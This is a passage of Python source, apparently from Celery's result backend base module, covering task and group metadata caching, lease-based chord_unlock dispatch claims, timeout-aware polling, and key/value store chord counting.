        """Get task meta from backend.

        if always_retry_backend_operation is activated, in the event of a recoverable exception,
        then retry operation with an exponential backoff until a limit has been reached.
        """
        self._ensure_not_eager()
        if cache:
            try:
                return self._cache[task_id]
            except KeyError:
                pass

        meta = self._ensure_retryable(
            self._get_task_meta_for,
            task_id,
            fallback_exc=partial(BackendGetMetaError, task_id=task_id),
            fallback_msg="failed to get meta",
        )

        if cache and meta.get('status') == states.SUCCESS:
            self._cache[task_id] = meta
        return meta

    def reload_task_result(self, task_id):
        """Reload task result, even if it has been previously fetched."""
        self._cache[task_id] = self.get_task_meta(task_id, cache=False)

    def task_result_exists(self, task_id):
        """Check if a result exists in the backend for the given task ID.

        .. versionadded:: 5.7.0

        Returns:
            bool: :const:`True` if the backend has a result for the task,
                :const:`False` otherwise.
        """
        return self._get_task_meta_for(task_id)["status"] != states.PENDING

    def reload_group_result(self, group_id):
        """Reload group result, even if it has been previously fetched."""
        self._cache[group_id] = self.get_group_meta(group_id, cache=False)

    def get_group_meta(self, group_id, cache=True):
        self._ensure_not_eager()
        if cache:
            try:
                return self._cache[group_id]
            except KeyError:
                pass

        meta = self._ensure_retryable(self._restore_group, group_id)
        if cache and meta is not None:
            self._cache[group_id] = meta
        return meta

    def restore_group(self, group_id, cache=True):
        """Get the result for a group."""
        meta = self.get_group_meta(group_id, cache=cache)
        if meta:
            return meta['result']

    def save_group(self, group_id, result):
        """Store the result of an executed group."""
        return self._ensure_retryable(self._save_group, group_id, result)

    def delete_group(self, group_id):
        self._cache.pop(group_id, None)
        return self._ensure_retryable(self._delete_group, group_id)

    def cleanup(self):
        """Backend cleanup."""

    def process_cleanup(self):
        """Cleanup actions to do at the end of a task worker process."""

    def on_task_call(self, producer, task_id):
        return {}

    def add_to_chord(self, chord_id, result):
        raise NotImplementedError('Backend does not support add_to_chord')

    def on_chord_part_return(self, request, state, result, **kwargs):
        pass

    def set_chord_size(self, group_id, chord_size):
        pass

    #: How long (in seconds) a chord_unlock dispatch claim counts as
    #: owned by a live worker.  A claim older than this is treated as
    #: abandoned (its owner was lost before it could finish), so a
    #: redelivered chord_unlock may take it over instead of losing
    #: the chord body.  The lease only has to cover publishing the
    #: body (or failing the chord), which happens right after the
    #: claim is taken; joining the header happens before it.
    #: The trade-off is deliberate: a worker killed while it holds
    #: the claim delays the body by up to the lease, where the body
    #: used to be dispatched again almost immediately.
    #: Each chord also leaves one more stored result,
    #: ``chord-unlock-claim-<group_id>``, until results expire, so
    #: anyone counting or cleaning the result table sees one extra
    #: row (or file) per chord.
    chord_unlock_claim_lease = 60.0

    def _chord_unlock_claim_id(self, group_id):
        """Synthetic result id under which the dispatch claim is stored."""
        return f'chord-unlock-claim-{group_id}'

    def try_claim_chord_unlock(self, group_id):
        """Claim the right to finish the chord waiting on ``group_id``.

        Backends without native chord support finish a chord in the
        ``celery.chord_unlock`` task, which records nothing about
        having dispatched the body.  With ``task_acks_late`` a worker
        lost after dispatching the body but before acking causes the
        broker to redeliver ``chord_unlock``, and the copy dispatched
        the body again (#11037).

        The claim is stored as an ordinary result under a synthetic
        id derived from the group id, so every backend that can store
        a result supports it through the semantics it already has:
        a lease is stored with state ``STARTED`` carrying a unique
        token and the time it was taken, and a finished dispatch is
        stored with state ``SUCCESS``, which the key/value, database,
        MongoDB and Cassandra backends already refuse to overwrite
        with a later result.  The stored claim expires like any other
        result (``result_expires`` and backend cleanup), mirroring
        the expiring ``done`` marker of the Redis backend.

        Returns a ``(status, token)`` pair:

        - ``('claimed', token)``: the caller owns the claim and must
          finish the chord, then call
          :meth:`mark_chord_unlock_dispatched`.  This is also
          returned when the backend cannot store or read the claim
          at all (for example the disabled backend): failing open
          preserves the previous at-least-once behaviour instead of
          losing the body.
        - ``('dispatched', None)``: a previous run already finished
          this chord; the caller must not dispatch or fail it again.
        - ``('in_progress', None)``: another live worker holds a
          fresh claim; the caller should poll again later rather
          than finish the chord itself.

        This is a check-and-set built from separate reads and
        writes, not a single atomic operation, so two copies running
        at exactly the same moment can still both claim.  It closes
        the reported case -- a redelivery that starts after the
        first run stored its claim -- and the token re-read after
        taking over an abandoned lease narrows the remaining race
        to copies whose claim writes interleave before either
        re-reads.  Backends that can decide the claim in one step
        override this: the database backend inserts the claim row
        against the unique ``task_id``, so exactly one copy wins.
        """
        from kombu.utils.uuid import uuid

        token = uuid()
        claim_id = self._chord_unlock_claim_id(group_id)
        try:
            meta = self.get_task_meta(claim_id, cache=False)
        except Exception:  # pylint: disable=broad-except
            return 'claimed', token
        if meta.get('status') == states.SUCCESS:
            return 'dispatched', None
        if meta.get('status') == states.STARTED:
            payload = meta.get('result')
            claimed_at = payload.get('claimed_at', 0) if isinstance(payload, dict) else 0
            try:
                claimed_at = float(claimed_at)
            except (TypeError, ValueError):
                claimed_at = 0.0
            if time.time() - claimed_at < self.chord_unlock_claim_lease:
                return 'in_progress', None
            # The lease was abandoned: fall through and take it over.
        try:
            self.store_result(
                claim_id,
                {'token': token, 'claimed_at': time.time()},
                states.STARTED,
            )
            meta = self.get_task_meta(claim_id, cache=False)
        except Exception:  # pylint: disable=broad-except
            return 'claimed', token
        if meta.get('status') == states.SUCCESS:
            return 'dispatched', None
        payload = meta.get('result')
        if not isinstance(payload, dict) or payload.get('token') != token:
            # Another copy stored its claim after ours.
            return 'in_progress', None
        return 'claimed', token

    def mark_chord_unlock_dispatched(self, group_id, token=None):
        """Record that the chord waiting on ``group_id`` was finished.

        Best effort: if storing the marker fails the claim lease is
        left behind and expires, after which a redelivery may finish
        the chord again -- the previous behaviour -- rather than the
        body being lost because of a failed marker write.
        """
        try:
            self.store_result(
                self._chord_unlock_claim_id(group_id),
                {'token': token, 'dispatched_at': time.time()},
                states.SUCCESS,
            )
        except Exception:  # pylint: disable=broad-except
            logger.warning(
                'Chord %r: could not store the chord_unlock dispatch '
                'marker; a redelivered chord_unlock may dispatch the '
                'body again', group_id, exc_info=True,
            )

    def reset_chord_unlock_claim(self, group_id):
        """Forget any dispatch claim for ``group_id``.

        Called when a new chord run is launched for the group, as a
        frozen chord can be reapplied under the same group id for a
        new run whose body must be dispatched again.  Best effort,
        like :meth:`mark_chord_unlock_dispatched`.
        """
        try:
            self.forget(self._chord_unlock_claim_id(group_id))
        except Exception:  # pylint: disable=broad-except
            logger.debug(
                'Chord %r: could not reset the chord_unlock dispatch '
                'claim', group_id, exc_info=True,
            )

    def fallback_chord_unlock(self, header_result, body, countdown=1,
                              **kwargs):
        kwargs['result'] = [r.as_tuple() for r in header_result]
        try:
            body_type = getattr(body, 'type', None)
        except NotRegistered:
            body_type = None

        queue = body.options.get('queue', getattr(body_type, 'queue', None))

        if queue is None:
            # fallback to default routing if queue name was not
            # explicitly passed to body callback
            queue = self.app.amqp.router.route(kwargs, body.name)['queue'].name

        priority = body.options.get('priority', getattr(body_type, 'priority', 0))

        stamps = body.options.get('stamped_headers', ())
        routing_options = {}
        for option in ('exchange', 'exchange_type', 'routing_key', 'headers'):
            if option in stamps:
                continue
            value = body.options.get(option)
            if value is not None:
                routing_options[option] = value

        if 'exchange_type' not in routing_options:
            try:
                queue_obj = self.app.amqp.queues[queue] if isinstance(queue, str) else queue
                routing_options['exchange_type'] = queue_obj.exchange.type
            except (AttributeError, KeyError):
                pass
        if 'exchange_type' in routing_options:
            # unlock_chord needs this for retries.
            kwargs['_chord_unlock_exchange_type'] = routing_options['exchange_type']

        # A new chord run starts here: clear the dispatch claim of
        # any previous run under the same group id, so only copies of
        # this run's chord_unlock are deduplicated against each other.
        self.reset_chord_unlock_claim(header_result.id)

        self.app.tasks['celery.chord_unlock'].apply_async(
            (header_result.id, body,), kwargs,
            countdown=countdown,
            queue=queue,
            priority=priority,
            **routing_options,
        )

    def ensure_chords_allowed(self):
        pass

    def apply_chord(self, header_result_args, body, **kwargs):
        self.ensure_chords_allowed()
        header_result = self.app.GroupResult(*header_result_args)
        self.fallback_chord_unlock(header_result, body, **kwargs)

    def current_task_children(self, request=None):
        request = request or getattr(get_current_task(), 'request', None)
        if request:
            return [r.as_tuple() for r in getattr(request, 'children', [])]

    def __reduce__(self, args=(), kwargs=None):
        kwargs = {} if not kwargs else kwargs
        return (unpickle_backend, (self.__class__, args, kwargs))


class SyncBackendMixin:
    def iter_native(self, result, timeout=None, interval=0.5, no_ack=True,
                    on_message=None, on_interval=None):
        self._ensure_not_eager()
        results = result.results
        if not results:
            return

        task_ids = set()
        for result in results:
            if isinstance(result, ResultSet):
                yield result.id, result.results
            else:
                task_ids.add(result.id)

        yield from self.get_many(
            task_ids,
            timeout=timeout, interval=interval, no_ack=no_ack,
            on_message=on_message, on_interval=on_interval,
        )

    def wait_for_pending(self, result, timeout=None, interval=0.5,
                         no_ack=True, on_message=None, on_interval=None,
                         callback=None, propagate=True):
        self._ensure_not_eager()
        if on_message is not None:
            raise ImproperlyConfigured(
                'Backend does not support on_message callback')

        meta = self.wait_for(
            result.id, timeout=timeout,
            interval=interval,
            on_interval=on_interval,
            no_ack=no_ack,
        )
        if meta:
            result._maybe_set_cache(meta)
            return result.maybe_throw(propagate=propagate, callback=callback)

    def wait_for(self, task_id,
                 timeout=None, interval=0.5, no_ack=True, on_interval=None):
        """Wait for task and return its result.

        If the task raises an exception, this exception
        will be re-raised by :func:`wait_for`.

        Raises:
            celery.exceptions.TimeoutError:
                If `timeout` is not :const:`None`, and the operation
                takes longer than `timeout` seconds.
        """
        self._ensure_not_eager()

        time_elapsed = 0.0

        while 1:
            started = monotonic()
            meta = self.get_task_meta(task_id)
            if meta['status'] in states.READY_STATES:
                return meta
            if on_interval:
                on_interval()
            # Count the poll itself (backend request + callback) against
            # the deadline, not just the sleep between polls, so a slow
            # backend cannot push the wait past the timeout.
            time_elapsed += monotonic() - started
            if timeout is not None and time_elapsed >= timeout:
                raise TimeoutError('The operation timed out.')
            # avoid hammering the CPU checking status. Never sleep past the
            # deadline: with the sleep first, timeout=0 blocked for a whole
            # interval before giving up, and any timeout below interval
            # overshot to interval.
            nap = interval if timeout is None else min(interval, timeout - time_elapsed)
            time.sleep(nap)
            time_elapsed += nap

    def add_pending_result(self, result, weak=False):
        return result

    def remove_pending_result(self, result):
        return result

    @property
    def is_async(self):
        return False


class BaseBackend(Backend, SyncBackendMixin):
    """Base (synchronous) result backend."""


BaseDictBackend = BaseBackend  # XXX compat


class BaseKeyValueStoreBackend(Backend):
    key_t = ensure_bytes
    task_keyprefix = 'celery-task-meta-'
    group_keyprefix = 'celery-taskset-meta-'
    chord_keyprefix = 'chord-unlock-'
    implements_incr = False
    #: Set by backends with ``_add_chord_key(key, token)``: add unless present.
    implements_add = False

    def __init__(self, *args, **kwargs):
        if hasattr(self.key_t, '__func__'):  # pragma: no cover
            self.key_t = self.key_t.__func__  # remove binding
        super().__init__(*args, **kwargs)
        self._chord_expires = self.app.conf.get('result_chord_expires')
        self._add_global_keyprefix()
        self._encode_prefixes()
        if self.implements_incr:
            self.apply_chord = self._apply_chord_incr

    @property
    def chord_expires(self):
        if self._chord_expires is None:
            return self.expires
        return self.prepare_expires(self._chord_expires, type=int)

    @property
    def _chord_result_expires(self):
        # Header results and a saved GroupResult are also read by users, so
        # never keep them for less than result_expires (0 means no expiry).
        expires = self.chord_expires
        if not expires or not self.expires:
            return 0
        return max(expires, self.expires)

    def _add_global_keyprefix(self):
        """
        This method prepends the global keyprefix to the existing keyprefixes.

        This method checks if a global keyprefix is configured in `result_backend_transport_options` using the
        `global_keyprefix` key. If so, then it is prepended to the task, group and chord key prefixes.
        """
        global_keyprefix = self.app.conf.get('result_backend_transport_options', {}).get("global_keyprefix", None)
        if global_keyprefix:
            if global_keyprefix[-1] not in ':_-.':
                global_keyprefix += '_'
            self.task_keyprefix = f"{global_keyprefix}{self.task_keyprefix}"
            self.group_keyprefix = f"{global_keyprefix}{self.group_keyprefix}"
            self.chord_keyprefix = f"{global_keyprefix}{self.chord_keyprefix}"

    def _encode_prefixes(self):
        self.task_keyprefix = self.key_t(self.task_keyprefix)
        self.group_keyprefix = self.key_t(self.group_keyprefix)
        self.chord_keyprefix = self.key_t(self.chord_keyprefix)

    def get(self, key):
        raise NotImplementedError('Must implement the get method.')

    def mget(self, keys):
        raise NotImplementedError('Does not support get_many')

    def _set_with_state(self, key, value, state):
        return self.set(key, value)

    def set(self, key, value):
        raise NotImplementedError('Must implement the set method.')

    def delete(self, key):
        raise NotImplementedError('Must implement the delete method')

    def incr(self, key):
        raise NotImplementedError('Does not implement incr')

    def _chord_key_expires(self, result_ttl=None):
        # Twice the header results' lifetime, including the backend's own
        # result TTL: a header's key outlives its result, and the done key
        # outlives late copies of header tasks. 0 means no expiry.
        expires = self._chord_result_expires
        return 2 * int(max(expires, result_ttl or 0)) if expires else 0

    def _claim_chord(self, group_id):
        """Return :const:`True` for the one run that completes or fails it."""
        return self._add_chord_key(self._get_key_for_chord_done(group_id), uuid())

    def _fail_chord_once(self, request, message):
        if self._claim_chord(request.group):
            try:
                raise ChordError(message)
            except ChordError as exc:
                self.chord_error_from_stack(
                    maybe_signature(request.chord, app=self.app), exc)

    def _chord_part_returns(self, request):
        """Record that a header part returned; fail the chord if it can't."""
        if not self.implements_add:
            return True
        # A failure is stored even when the result is ignored, if the task
        # sets store_errors_even_if_ignored: only a header with nothing
        # stored fails the chord here.
        if (_is_request_ignore_result(request)
                and self._missing_results([request.id])):
            self._fail_chord_once(
                request, f'Chord header task {request.task}[{request.id}] '
                'ignores its result: header tasks must store it')
            return False
        self._add_chord_key(
            self._get_key_for_chord_part(request.group, request.id), uuid())
        return True

    def _delete_chord_part_keys(self, group_id, deps):
        # The chord's done key stays: it stops a late copy of a header task.
        # Header entries can share a task id, and so a key.
        if self.implements_add:
            self._delete_keys(list(dict.fromkeys(
                self._get_key_for_chord_part(group_id, task_id)
                for task_id in self._chord_header_task_ids(deps))))

    def _chord_header_task_ids(self, deps):
        """Return the ids of the tasks that return to the chord.

        A header entry is a group when a chain in the header ends in one:
        the tasks of the group return to the chord, each with its own
        result, and the group stores none.
        """
        def task_ids(results):
            for result in results:
                if isinstance(result, ResultSet):
                    yield from task_ids(result.results)
                else:
                    yield result.id
        return list(task_ids(deps.results))

    def _chord_header_size(self, deps):
        """Return the number of header tasks that return to the chord."""
        # A group in the header is one entry, and each of its tasks returns.
        return len(deps) + (
            len(self._chord_header_task_ids(deps)) - len(deps.results))

    def _delete_keys(self, keys):
        for key in keys:
            self.delete(key)

    def _get_key_for_chord_done(self, group_id):
        # As a str, so that every backend reads it back with mget().
        return bytes_to_str(self.get_key_for_chord(group_id, '.done'))

    def _get_key_for_chord_part(self, group_id, task_id):
        # As a str, so that every backend reads it back with mget().
        return bytes_to_str(self.get_key_for_chord(group_id, f'.{task_id}'))

    def _chord_keys_exist(self, keys):
        values = self.mget(keys)
        if hasattr(values, 'items'):
            values = [values.get(key) for key in keys]
        return [value is not None for value in values]

    def _complete_chord_once(self, request, deps):
        """Return :const:`True` for the one run that completes the chord.

        A missing result whose header returned was lost: fail the chord.
        """
        missing = self._missing_results(self._chord_header_task_ids(deps))
        if missing and all(self._chord_keys_exist([
                self._get_key_for_chord_part(request.group, task_id)
                for task_id in missing])):
            # A header stores its result before its key, so one that
            # returned between the two reads shows up on a second read.
            missing = self._missing_results(missing)
            if missing:
                self._fail_chord_once(
                    request,
                    f'Chord header results missing: {", ".join(missing)}')
        return not missing and self._claim_chord(request.group)

    def _missing_results(self, ids):
        ready = self._mget_to_results(
            self.mget([self.get_key_for_task(task_id) for task_id in ids]), ids)
        return [task_id for task_id in ids if task_id not in ready]

    def expire(self, key, value):
        pass

    def get_key_for_task(self, task_id, key=''):
        """Get the cache key for a task by id."""
        if not task_id:
            raise ValueError(f'task_id must not be empty. Got {task_id} instead.')
        return self._get_key_for(self.task_keyprefix, task_id, key)

    def get_key_for_group(self, group_id, key=''):
        """Get the cache key for a group by id."""
        if not group_id:
            raise ValueError(f'group_id must not be empty. Got {group_id} instead.')
        return self._get_key_for(self.group_keyprefix, group_id, key)

    def get_key_for_chord(self, group_id, key=''):
        """Get the cache key for the chord waiting on group with given id."""
        if not group_id:
            raise ValueError(f'group_id must not be empty. Got {group_id} instead.')
        return self._get_key_for(self.chord_keyprefix, group_id, key)

    def _get_key_for(self, prefix, id, key=''):
        key_t = self.key_t
        if isinstance(id, UUID):
            id = str(id)

        return key_t('').join([
            prefix, key_t(id), key_t(key),
        ])

    def _strip_prefix(self, key):
        """Take bytes: emit string."""
        key = self.key_t(key)
        for prefix in self.task_keyprefix, self.group_keyprefix:
            if key.startswith(prefix):
                return bytes_to_str(key[len(prefix):])
        return bytes_to_str(key)

    def _filter_ready(self, values, READY_STATES=states.READY_STATES):
        for k, value in values:
            if value is not None:
                value = self.decode_result(value)
                if value['status'] in READY_STATES:
                    yield k, value

    def _mget_to_results(self, values, keys, READY_STATES=states.READY_STATES):
        if hasattr(values, 'items'):
            # client returns dict so mapping preserved.
            return {
                self._strip_prefix(k): v
                for k, v in self._filter_ready(values.items(), READY_STATES)
            }
        else:
            # client returns list so need to recreate mapping.
            return {
                bytes_to_str(keys[i]): v
                for i, v in self._filter_ready(enumerate(values), READY_STATES)
            }

    def get_many(self, task_ids, timeout=None, interval=0.5, no_ack=True,
                 on_message=None, on_interval=None, max_iterations=None,
                 READY_STATES=states.READY_STATES):
        interval = 0.5 if interval is None else interval
        ids = task_ids if isinstance(task_ids, set) else set(task_ids)
        cached_ids = set()
        cache = self._cache
        for task_id in ids:
            try:
                cached = cache[task_id]
            except KeyError:
                pass
            else:
                if cached['status'] in READY_STATES:
                    yield bytes_to_str(task_id), cached
                    cached_ids.add(task_id)

        ids.difference_update(cached_ids)
        iterations = 0
        time_elapsed = 0.0
        while ids:
            keys = list(ids)
            started = monotonic()
            r = self._mget_to_results(self.mget([self.get_key_for_task(k)
                                                 for k in keys]), keys, READY_STATES)
            cache.update(r)
            ids.difference_update({bytes_to_str(v) for v in r})
            # Count the backend request against the deadline, not just the
            # sleep between polls, so a slow backend cannot push the wait
            # past the timeout.
            time_elapsed += monotonic() - started
            for key, value in r.items():
                if on_message is not None:
                    on_message(value)
                yield bytes_to_str(key), value
            if not ids:
                # everything asked for has been handed back, so there is
                # nothing left to time out on. wait_for checks the same way,
                # returning a ready result before it looks at the deadline.
                break
            if timeout is not None and time_elapsed >= timeout:
                raise TimeoutError(f'Operation timed out ({timeout})')
            if on_interval:
                started = monotonic()
                on_interval()
                time_elapsed += monotonic() - started
            if timeout is not None and time_elapsed >= timeout:
                raise TimeoutError(f'Operation timed out ({timeout})')
            iterations += 1
            if max_iterations and iterations >= max_iterations:
                # no further check follows this one, so sleeping would only
                # delay the caller (e.g. ResultSet._iter_meta polls with
                # max_iterations=1 and paid one full interval for it)
                break
            # don't busy loop, and never sleep past the deadline: with the
            # deadline counted in whole intervals, timeout=0 waited forever
            # and any timeout below interval overshot to interval.
            nap = interval if timeout is None else min(interval,
                                                       timeout - time_elapsed)
            time.sleep(nap)
            time_elapsed += nap

    def _forget(self, task_id):
        self.delete(self.get_key_for_task(task_id))

    def _store_result(self, task_id, result, state,
                      traceback=None, request=None, **kwargs):
        meta = self._get_result_meta(result=result, state=state,
                                     traceback=traceback, request=request)
        meta['task_id'] = bytes_to_str(task_id)

        # Retrieve metadata from the backend, if the status
        # is a success then we ignore any following update to the state.
        # This solves a task deduplication issue because of network
        # partitioning or lost workers. This issue involved a race condition
        # making a lost task overwrite the last successful result in the
        # result backend.
        current_meta = self._get_task_meta_for(task_id)

        if current_meta['status'] == states.SUCCESS:
            return result

        try:
            self._set_with_state(self.get_key_for_task(task_id), self.encode(meta), state)
        except BackendStoreError as ex:
            raise BackendStoreError(str(ex), state=state, task_id=task_id) from ex

        return result

    def _save_group(self, group_id, result):
        self._set_with_state(self.get_key_for_group(group_id),
                             self.encode({'result': result.as_tuple()}), states.SUCCESS)
        return result

    def _delete_group(self, group_id):
        self.delete(self.get_key_for_group(group_id))

    def _get_task_meta_for(self, task_id):
        """Get task meta-data for a task by id."""
        meta = self.get(self.get_key_for_task(task_id))
        if not meta:
            return {'status': states.PENDING, 'result': None}
        return self.decode_result(meta)

    def task_result_exists(self, task_id):
        """Check if a result exists in the backend for the given task ID.

        This overrides the base implementation to directly check for
        the existence of the key in the store, which is more accurate
        than checking the status since tasks stored with PENDING status
        would still be detected.

        .. versionadded:: 5.7.0

        Returns:
            bool: :const:`True` if the backend has a result for the task,
                :const:`False` otherwise.
        """
        return bool(self.get(self.get_key_for_task(task_id)))

    def _restore_group(self, group_id):
        """Get task meta-data for a task by id."""
        meta = self.get(self.get_key_for_group(group_id))
        # previously this was always pickled, but later this
        # was extended to support other serializers, so the
        # structure is kind of weird.
        if meta:
            meta = self.decode(meta)
            result = meta['result']
            meta['result'] = result_from_tuple(result, self.app)
            return meta

    def _apply_chord_incr(self, header_result_args, body, **kwargs):
        self.ensure_chords_allowed()
        header_result = self.app.GroupResult(*header_result_args)
        header_result.save(backend=self)
        self.expire(self.get_key_for_group(header_result.id),
                    self._chord_result_expires)

    def on_chord_part_return(self, request, state, result, **kwargs):
        if not self.implements_incr:
            return
        app = self.app
        gid = request.group
        if not gid:
            return
        key = self.get_key_for_chord(gid)
        # The chord size is set in the request when the chord is applied.
        # Restoring the group loads every header result, so with the size
        # only the part completing the chord restores it, else a chord of
        # N tasks loads the group N times (#11045).  Before counting, the
        # done key stops a copy of a header task returning after the chord
        # completed, as the restored group does without the size.
        size = request.chord.get("chord_size")
        sized = size is not None and self.implements_add
        if sized:
            if self._chord_keys_exist([self._get_key_for_chord_done(gid)])[0]:
                return
        else:
            deps = self._restore_chord_group(request)
            if deps is None:
                return
        if not self._chord_part_returns(request):
            return
        val = self.incr(key)
        if sized:
            if val < size:
                self._expire_chord_part(gid, request)
                return
            deps = self._restore_chord_group(request)
            if deps is None:
                return
        # Fall back to the number of dependencies in the restored group
        # for chords applied without a size (a generator header, or a
        # message from an older version).
        if size is None:
            size = self._chord_header_size(deps)
        if val > size and not self.implements_add:  # pragma: no cover
            logger.warning('Chord counter incremented too many times for %r',
                           gid)
        elif val >= size:
            # A header task that runs again counts again, so the counter can
            # reach the size before every header returned.
            if self.implements_add and not self._complete_chord_once(
                    request, deps):
                return
            callback = maybe_signature(request.chord, app=app)
            j = deps.join_native if deps.supports_native_join else deps.join
            try:
                with allow_join_result():
                    ret = j(
                        timeout=app.conf.result_chord_join_timeout,
                        propagate=True)
            except Exception as exc:  # pylint: disable=broad-except
                try:
                    culprit = next(deps._failed_join_report())
                    reason = 'Dependency {0.id} raised {1!r}'.format(
                        culprit, exc,
                    )
                except StopIteration:
                    reason = repr(exc)
                logger.exception('Chord %r raised: %r', gid, reason)
                chord_error = _create_chord_error_with_cause(message=reason, original_exc=exc)
                self.chord_error_from_stack(callback=callback, exc=chord_error)
            else:
                try:
                    app.amqp._retry_publish(callback.delay, ret)
                except Exception as exc:  # pylint: disable=broad-except
                    logger.exception('Chord %r raised: %r', gid, exc)
                    chord_error = _create_chord_error_with_cause(
                        message=f'Callback error: {exc!r}', original_exc=exc
                    )
                    self.chord_error_from_stack(callback=callback, exc=chord_error)
            finally:
                deps.delete()
                self.delete(key)
                self._delete_chord_part_keys(gid, deps)
                # The chord is done: give the header results back their
                # normal lifetime.
                for task_id in self._chord_header_task_ids(deps):
                    self.expire(self.get_key_for_task(task_id), self.expires)
        else:
            self._expire_chord_part(gid, request)

    def _restore_chord_group(self, request):
        """Return the chord's header group, or :const:`None` once handled."""
        gid = request.group
        try:
            deps = GroupResult.restore(gid, backend=self)
        except Exception as exc:  # pylint: disable=broad-except
            callback = maybe_signature(request.chord, app=self.app)
            logger.exception('Chord %r raised: %r', gid, exc)
            self.chord_error_from_stack(
                callback,
                ChordError(f'Cannot restore group: {exc!r}'),
            )
            return None
        if deps is None:
            # A copy that returns after the chord completed finds it claimed.
            # Otherwise the group expired: fail the chord, once.
            if self.implements_add and not self._claim_chord(gid):
                return None
            try:
                raise ValueError(gid)
            except ValueError as exc:
                callback = maybe_signature(request.chord, app=self.app)
                logger.exception('Chord callback %r raised: %r', gid, exc)
                self.chord_error_from_stack(
                    callback,
                    ChordError(f'GroupResult {gid} no longer exists'),
                )
        return deps

    def _expire_chord_part(self, gid, request):
        """Keep the chord alive after a part that doesn't complete it."""
        self.expire(self.get_key_for_chord(gid), self.chord_expires)
        # The last part joins every header result, so keep this one too.
        self.expire(self.get_key_for_group(gid), self._chord_result_expires)
        self.expire(self.get_key_for_task(request.id),
                    self._chord_result_expires)


class KeyValueStoreBackend(BaseKeyValueStoreBackend, SyncBackendMixin):
    """Result backend base class for key/value stores."""


class DisabledBackend(BaseBackend):
    """Dummy result backend."""

    _cache = {}  # need this attribute to reset cache in tests.

    def store_result(self, *args, **kwargs):
        pass

    def ensure_chords_allowed(self):
        raise NotImplementedError(E_CHORD_NO_BACKEND.strip())

    def _is_disabled(self, *args, **kwargs):
        raise NotImplementedError(E_NO_BACKEND.strip())

    def as_uri(self, *args, **kwargs):
        return 'disabled://'

    get_state = get_status = get_result = get_traceback = _is_disabled
    get_task_meta_for = wait_for = get_many = _is_disabled
